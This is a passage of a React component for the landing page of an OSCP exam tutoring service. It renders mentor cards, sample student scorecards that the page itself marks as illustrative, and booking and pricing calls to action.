                <div className="card-body gap-5 p-5 sm:p-6">
                  <div className="flex flex-wrap items-start justify-between gap-4 border-b border-base-300 pb-4">
                    <div className="flex items-center gap-3.5">
                      <div className="avatar avatar-placeholder">
                        <div className="w-14 border border-base-300 bg-base-300 text-base-content">
                          <span className="font-display text-base">{mentor.initials}</span>
                        </div>
                      </div>
                      <div>
                        <h3 className="font-display text-lg text-base-content">{mentor.name}</h3>
                        <p className="font-mono text-xs text-secondary">{mentor.role}</p>
                        <p className="mt-0.5 font-mono text-xs text-base-content/65">
                          {mentor.handle} · {mentor.timezone}
                        </p>
                      </div>
                    </div>

                    <div className="border border-base-300 bg-base-100 px-3 py-1.5 text-right font-mono text-xs">
                      <div className="font-semibold tabular-nums text-success">
                        {mentor.examScore}
                      </div>
                      <div className="tabular-nums text-base-content/65">{mentor.examDuration}</div>
                    </div>
                  </div>

                  <div className="border-l-2 border-secondary bg-base-100 px-3.5 py-2.5 text-xs leading-relaxed text-base-content/85">
                    <span className="font-mono font-semibold text-base-content">
                      ATTEMPT RECORD:
                    </span>{' '}
                    {mentor.attemptHistory}
                  </div>

                  <ul className="space-y-2 text-sm text-base-content/85">
                    {mentor.specialties.slice(0, 3).map((item) => (
                      <li key={item} className="flex items-start gap-2.5">
                        <Check
                          className="mt-0.5 size-4 shrink-0 text-secondary"
                          aria-hidden="true"
                        />
                        <span>{item}</span>
                      </li>
                    ))}
                  </ul>

                  <div className="flex flex-wrap items-center gap-1.5 pt-1">
                    {mentor.favoriteTools.map((tool) => (
                      <span key={tool} className="badge badge-ghost badge-sm font-mono">
                        {tool}
                      </span>
                    ))}
                  </div>

                  <div className="card-actions justify-between border-t border-base-300 pt-4">
                    <span className="font-mono text-xs text-base-content/65">
                      {mentor.workstationTag}
                    </span>
                    <Link
                      to="/mentors"
                      className="link link-hover inline-flex items-center gap-1 font-mono text-xs text-secondary"
                    >
                      <span>Inspect {mentor.name.split(' ')[0]}&apos;s exam playbook</span>
                      <ArrowRight className="size-3.5" aria-hidden="true" />
                    </Link>
                  </div>
                </div>
              </article>
            ))}
          </div>
        </div>
      </section>

      {/* Band 6: Sample Student Outcomes + Final Workstation Conversion Strip */}
      <section className="bg-base-200/40">
        <div className="mx-auto max-w-7xl px-4 py-14 sm:px-6 lg:py-16">
          <div className="flex flex-col justify-between gap-3 sm:flex-row sm:items-end">
            <div className="space-y-1.5">
              <h2 className="font-display text-2xl leading-snug tracking-tight text-base-content sm:text-3xl">
                Sample Student Exam Scorecards
              </h2>
              <div className="flex flex-wrap items-center gap-2 font-mono text-xs text-base-content/70">
                <span className="badge badge-outline badge-sm font-mono">
                  SAMPLE COHORT RECORDS
                </span>
                <span>Illustrative outcomes demonstrating blocker-to-pass progression</span>
              </div>
            </div>
            <Link to="/pricing" className="link link-hover font-mono text-xs text-secondary">
              Compare packages &amp; refund policy →
            </Link>
          </div>

          <div className="mt-8 grid grid-cols-1 gap-5 md:grid-cols-3">
            {SAMPLE_OUTCOMES.map((outcome) => (
              <article
                key={outcome.id}
                className="card card-border border-base-300 bg-base-100"
              >
                <div className="card-body gap-4 p-5">
                  <div className="flex flex-wrap items-center justify-between gap-2 border-b border-base-300 pb-3">
                    <span className="badge badge-success badge-sm font-mono tabular-nums">
                      {outcome.score}
                    </span>
                    <span className="font-mono text-xs tabular-nums text-base-content/65">
                      TIME: {outcome.timeTaken}
                    </span>
                  </div>

                  <div>
                    <h3 className="font-mono text-sm font-semibold text-base-content">
                      {outcome.student}
                    </h3>
                    <p className="mt-0.5 text-xs text-base-content/70">{outcome.background}</p>
                    <span className="badge badge-ghost badge-sm mt-2 font-mono">
                      {outcome.track}
                    </span>
                  </div>

                  <div className="border border-base-300 bg-base-200 p-3 text-xs leading-relaxed text-base-content/80">
                    <span className="font-mono font-semibold text-base-content">BEFORE:</span>{' '}
                    {outcome.beforeBlocker}
                  </div>

                  <p className="text-sm leading-relaxed text-base-content/85">
                    &ldquo;{outcome.quote}&rdquo;
                  </p>
                </div>
              </article>
            ))}
          </div>

          {/* Final Workstation Conversion Strip */}
          <div className="mt-12 border border-base-300 bg-neutral p-6 text-neutral-content sm:p-10">
            <div className="grid grid-cols-1 items-center gap-8 lg:grid-cols-12">
              <div className="space-y-4 lg:col-span-8">
                <h2 className="font-display text-2xl leading-tight tracking-tight text-neutral-content sm:text-3xl lg:text-4xl">
                  Audit Your OSCP Readiness Before Paying Anything.
                </h2>
                <p className="max-w-2xl text-sm leading-relaxed text-neutral-content/80 sm:text-base">
                  Book a free 20-minute diagnostic call with Devon or Tomas. Bring your current lab
                  box count, target exam date, or one host where you stalled. We will tell you
                  honestly whether you need a single 90-minute pairing session or a structured
                  sprint.
                </p>

                <div className="flex flex-wrap gap-3 pt-1 font-mono text-xs">
                  {TUTORING_PACKAGES.map((pkg) => (
                    <div
                      key={pkg.id}
                      className="border border-base-300/70 bg-base-100/10 px-3 py-1.5 text-neutral-content"
                    >
                      <span>{pkg.name}: </span>
                      <span className="font-semibold tabular-nums">${pkg.priceUsd}</span>
                    </div>
                  ))}
                </div>
              </div>

              <div className="flex flex-col gap-3 lg:col-span-4 lg:items-end">
                <Link to="/book" className="btn btn-primary w-full font-mono sm:w-auto">
                  <Calendar className="size-4" aria-hidden="true" />
                  <span>Book Free 20-Min Diagnostic</span>
                  <ArrowRight className="size-4" aria-hidden="true" />
                </Link>
                <Link to="/pricing" className="btn btn-outline w-full font-mono sm:w-auto">
                  <Layers className="size-4" aria-hidden="true" />
                  <span>Compare Tutoring Packages</span>
                </Link>
                <span className="font-mono text-xs text-neutral-content/70">
                  2 open cohort seats · Replies within 12 hours
                </span>
              </div>
            </div>
          </div>
        </div>
      </section>
    </div>
  );
}
